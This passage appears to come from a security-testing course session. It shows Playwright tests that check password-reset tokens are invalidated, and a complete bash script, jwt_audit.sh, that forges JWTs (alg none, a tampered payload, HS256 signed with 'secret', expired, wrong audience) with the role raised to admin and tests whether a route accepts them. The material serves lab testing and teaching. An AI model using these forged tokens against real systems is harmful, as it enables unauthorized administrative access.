    knownVulnerability(labMode, 'FP-SEC-306 outstanding reset tokens stay valid after a successful reset');
    const [older, newer] = await resetTokens(request, 2);
    expect((await request.post('/api/v1/auth/reset', { data: { token: newer, newPassword: 'Alpha#2026-Reset-01' } })).status()).toBe(200);
    const again = await request.post('/api/v1/auth/reset', { data: { token: older, newPassword: 'Alpha#2026-Reset-02' } });
    expect(again.status()).toBe(400);
    expect(await again.json()).toEqual({ error: 'invalid_token', message: 'Reset token is invalid or expired' });
  });

  test('FP-SEC-306 retest: issuing a new reset link invalidates the older one (no reset needed)', async ({ request, lab, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-306 older reset tokens stay valid after a newer one is issued');
    const [older, newer] = await resetTokens(request, 2);
    const viaOlder = await request.post('/api/v1/auth/reset', { data: { token: older, newPassword: 'Alpha#2026-Reset-01' } });
    expect(viaOlder.status()).toBe(400);
    // the newest link still works – and the old password is gone
    expect((await request.post('/api/v1/auth/reset', { data: { token: newer, newPassword: 'Alpha#2026-Reset-02' } })).status()).toBe(200);
    expect((await lab.loginResponse(USERS.alice.email, USERS.alice.password)).status()).toBe(401);
    expect((await lab.loginResponse(USERS.alice.email, 'Alpha#2026-Reset-02')).status()).toBe(200);
  });

  test('FP-SEC-306 retest: a password change invalidates every outstanding reset link', async ({ request, lab, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-306 reset tokens survive a password change');
    const [pending] = await resetTokens(request, 1);
    const h = await lab.as(USERS.alice);
    const changed = await request.post('/api/v1/auth/change-password', {
      headers: h, data: { currentPassword: USERS.alice.password, newPassword: 'Alpha#2026-Changed-01' },
    });
    expect(changed.status()).toBe(200);
    const r = await request.post('/api/v1/auth/reset', { data: { token: pending, newPassword: 'Alpha#2026-Reset-09' } });
    expect(r.status()).toBe(400);
    expect((await lab.loginResponse(USERS.alice.email, 'Alpha#2026-Changed-01')).status()).toBe(200);
  });
});
```

### The practical mission – `jwt_audit.sh`

The complete script from `examples/s3/tools/` (the basis for the mission bonus):

```bash
#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Session 3 · jwt_audit.sh – 6 negative JWT checks for one protected route
# Usage: bash jwt_audit.sh <BASE> <legitimate JWT> [route]      e.g.  bash jwt_audit.sh http://localhost:3001 "$TOKEN" /api/v1/admin/users
# Exit code 1 if ANY forged token is accepted (status != 401) → can stop a CI job.
# ⚖️ Only against your own lab / test environment, only with tokens issued to your test accounts.
set -u
BASE="${1:?BASE}"; TOKEN="${2:?JWT}"; ROUTE="${3:-/api/v1/admin/users}"
b64url() { printf '%s' "$1" | base64 | tr -d '\n=' | tr '+/' '-_'; }
part()   { local s; s=$(printf '%s' "$TOKEN" | cut -d. -f"$1" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; }
hs256()  { printf '%s' "$1" | openssl dgst -sha256 -hmac "$2" -binary | base64 | tr -d '=\n' | tr '+/' '-_'; }
H=$(printf '%s' "$TOKEN" | cut -d. -f1); S=$(printf '%s' "$TOKEN" | cut -d. -f3)
PAY=$(part 2)
ADMIN=$(printf '%s' "$PAY" | sed -E 's/"role":"[a-z]+"/"role":"admin"/')
NOW=$(date +%s)
EXPIRED=$(printf '%s' "$PAY" | sed -E "s/\"exp\":[0-9]+/\"exp\":$(( NOW - 3600 ))/")
OTHER_AUD=$(printf '%s' "$PAY" | sed -E 's/"aud":"[^"]*"/"aud":"another-service"/')
HN=$(b64url '{"alg":"none","typ":"JWT"}'); HS=$(b64url '{"alg":"HS256","typ":"JWT"}')
declare -a NAMES TOKENS
NAMES+=("alg none + role admin");             TOKENS+=("$HN.$(b64url "$ADMIN").")
NAMES+=("alg NONE (upper case)");             TOKENS+=("$(b64url '{"alg":"NONE","typ":"JWT"}').$(b64url "$ADMIN").")
NAMES+=("payload changed, original sig");     TOKENS+=("$H.$(b64url "$ADMIN").$S")
NAMES+=("HS256 signed with 'secret'");        TOKENS+=("$HS.$(b64url "$ADMIN").$(hs256 "$HS.$(b64url "$ADMIN")" secret)")
NAMES+=("expired 1h ago, signed 'secret'");   TOKENS+=("$HS.$(b64url "$EXPIRED").$(hs256 "$HS.$(b64url "$EXPIRED")" secret)")
NAMES+=("other audience, signed 'secret'");   TOKENS+=("$HS.$(b64url "$OTHER_AUD").$(hs256 "$HS.$(b64url "$OTHER_AUD")" secret)")
fail=0
printf '%-36s %s\n' "check ($ROUTE)" "status"
for i in "${!NAMES[@]}"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$BASE$ROUTE" -H "Authorization: Bearer ${TOKENS[$i]}")
  verdict="OK"; [ "$code" != "401" ] && { verdict="ACCEPTED → finding"; fail=1; }
  printf '%-36s %s  %s\n' "${NAMES[$i]}" "$code" "$verdict"
done
exit $fail
```
